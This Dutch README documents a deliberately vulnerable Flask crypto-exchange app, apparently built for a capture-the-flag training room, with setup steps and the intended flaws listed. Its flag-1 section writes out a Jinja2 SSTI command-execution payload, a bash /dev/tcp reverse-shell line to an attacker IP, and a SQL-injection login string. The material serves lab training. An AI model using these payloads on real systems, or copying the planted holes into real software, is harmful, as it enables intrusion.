# Void-Chain Portaal — Crew-handleiding

Interne handleiding voor de Void-Chain-crew. Dit is het **webapp-gedeelte** van
de Void-Chain TryHackMe-room: een nep-cryptobeurs die **bewust kwetsbaar** is.
Het is de voordeur van de room (vlag 1).

> ⚠️ **Veiligheid:** deze app is met opzet onveilig (file upload → RCE, SQL-
> injectie, zwakke hashes). Draai hem **alleen op de geïsoleerde oefen-VM**. Zet
> hem nooit op een echt netwerk, het schoolnetwerk of het open internet.

---

## 1. Wat het is

Een kleine Flask-website voor "Void-Chain", een next-gen cryptobeurs. Drie publieke pagina's:

| Pagina   | URL         | Wat het doet                                          |
|----------|-------------|-------------------------------------------------------|
| Home     | `/`         | Landingspagina van de beurs (markten, reserves, cijfers). |
| Careers  | `/careers`  | Vacaturepagina met een **CV-upload** — dit is de ingang. |
| Login    | `/login`    | Login voor het handelsaccount — kwetsbaar voor SQL-injectie. |

Het doel van de aanvaller is de CV-upload misbruiken om een shell te krijgen
(vlag 1), daarna via de SQL-injectie op de login de gebruikersdatabase leegtrekken
(vlag 2), en ten slotte root worden en de wallet leegtrekken (vlag 3). **Alleen
vlag 1 en de login-injectie staan in deze repo** — zie [Status](#7-status--todo).

---

## 2. Vereisten

- Een Linux-VM (de room draait op Ubuntu Server).
- Python 3.10+.
- Poort **80** vrij (de app bindt hem, dus `sudo` nodig).

---

## 3. Eerste keer opzetten

Vanuit de map `flask-login/` op de VM:

```bash
python3 -m venv venv              # virtuele omgeving aanmaken
source venv/bin/activate          # activeren
pip install -r requirements.txt   # installeert Flask
```

De database (`void.db`) en de map `uploads/` worden automatisch aangemaakt bij de
eerste start — dat hoef je niet met de hand te doen.

---

## 4. De app draaien

```bash
sudo ./venv/bin/python app.py
```

- Bindt `0.0.0.0:80`, dus bereikbaar vanaf je Kali-machine op `http://<VM-IP>/`.
- `sudo` is nodig omdat poort 80 een geprivilegieerde poort is.
- `debug=True` staat **bewust aan** — het lekt stacktraces en SQL-fouten, die
  spelers als hint gebruiken. Laat dit aan staan.

Het IP van de VM vind je met `ip a`. Stop de app met `Ctrl+C`.

---

## 5. Mappenstructuur

```
flask-login/
├── app.py                 # startpunt (maakt de app, draait op :80)
├── requirements.txt       # Flask
├── void.db                # SQLite-database (auto-aangemaakt: users + wallets)
├── uploads/               # waar geüploade CV's landen (auto-aangemaakt)
└── portal/
    ├── __init__.py        # app-factory — registreert de pagina's, bouwt de DB
    ├── config.py          # bestandspaden (DB_PATH, UPLOAD_DIR)
    ├── db.py              # maakt + vult void.db (nep-users & wallets)
    ├── main.py            # de route van de homepage
    ├── auth.py            # de /login-route  (hier zit de SQL-injectie)
    ├── careers.py         # de /careers-upload (file upload + SSTI → RCE)
    ├── templates/         # alleen HTML (Jinja2)
    │   ├── base.html      # gedeelde layout: navbalk + footer
    │   ├── home.html      # landingspagina
    │   ├── careers.html   # vacatures + uploadformulier
    │   └── login.html     # loginformulier
    └── static/            # CSS en JS (gescheiden van de HTML)
        ├── css/style.css  # ALLE styling staat hier
        └── js/ticker.js   # nep "live" prijs-ticker op de homepage
```

**Uiterlijk aanpassen:** HTML staat in `templates/`, alle styling in
`static/css/style.css`. Zie je na een CSS-wijziging nog de oude stijl, doe dan een
harde refresh met **Ctrl+F5** (Flask cachet de bestanden in `/static/`).

---

## 6. De bewuste kwetsbaarheden

Dit zijn **features, geen bugs** — niet "repareren". Laat de `KWETSBAAR`-
commentaren in de code staan; die leggen de bedoeling uit.

1. **Unrestricted upload + SSTI → RCE** (`careers.py`, OWASP A01/A03) — de ingang.
2. **SQL-injectie** op het loginformulier (`auth.py`, OWASP A03).
3. **Ongesalte MD5-wachtwoordhashes** in de users-tabel (`db.py`, OWASP A02).

### Vlag 1 testen (het upload-pad)

Dit is de hoofdaanval en moet volledig werken vóór een checkpoint.

1. Zet op je Kali-machine een listener klaar:
   ```bash
   nc -lvnp 4444
   ```
2. Maak een webshell-bestand met de naam `cv.pdf.html` met een Jinja2-payload:
   ```
   {{ cycler.__init__.__globals__.os.popen(request.args.get('c')).read() }}
   ```
3. Upload het op `http://<VM-IP>/careers`.
4. Voer een commando uit vanuit de browser (de output verschijnt op de pagina):
   ```
   http://<VM-IP>/careers/uploads/cv.pdf.html?c=id
   ```
5. Upgrade naar een reverse shell (URL-encode de spaties/tekens):
   ```
   ?c=bash -c 'bash -i >& /dev/tcp/<KALI-IP>/4444 0>&1'
   ```
   Je listener vangt een shell als `www-data`.

> Het geüploade bestand gaat door Jinja2 **ongeacht de extensie**, dus de
> `.html`/`.pdf`-naam is puur voor de realiteit — elke naam werkt.

### De login-SQL-injectie testen

Op `/login`, in het gebruikersnaam-veld:
```
'or true--'

bij het wachtwoord kan je gwn iets invullen
```
De pagina toont elke gebruiker en diens MD5-hash. De hash van `dev`
(`21232f...1fc3`) is `md5("admin")` en kraakt direct met rockyou.

---

## 7. Status / TODO

Gebouwd en werkend in deze repo:

- [x] Home-, Careers- en Login-pagina's (volledig herontwerp, HTML/CSS gescheiden)
- [x] Vlag 1 — file upload + SSTI → RCE
- [x] Login-SQL-injectie + zwakke MD5-hashes (voedt vlag 2)
- [x] `flag1.txt`

Nog niet in deze repo (op de VM te zetten, of nog te bouwen):

- [ ] `flag2.txt` in `/home/dev/`
- [ ] Privilege escalation (`dev` → root via `sudo less`)
- [ ] `/root/wallet/` keystore, `drain.py` en `flag3.txt`
- [ ] De dwaalspoor-`.env`-sleutel (testnet / lege wallet)
- [ ] Wallet-admin-service op poort 8080 *(beslis: bouwen of uit het ontwerpdoc halen)*

---

## 8. Resetten tussen runs

- **Geüploade webshells wissen:** `rm -rf uploads/*`
- **Database opnieuw opbouwen:** `rm void.db` (wordt bij de volgende start
  opnieuw gegenereerd vanuit `db.py`).

---

## 9. Problemen oplossen

| Symptoom                             | Oplossing                                                   |
|--------------------------------------|-------------------------------------------------------------|
| `Permission denied` bij starten      | Poort 80 heeft `sudo` nodig.                                 |
| `Address already in use`             | Er draait nog een oude instantie: `sudo pkill -f app.py`.   |
| `No module named flask`              | Activeer de venv / `pip install -r requirements.txt`.       |
| CSS-wijzigingen verschijnen niet     | Harde refresh (Ctrl+F5) — `/static/` wordt gecachet.        |
| Upload werkt maar geen shell terug   | Check je Kali-IP in de payload en of de listener draait.    |
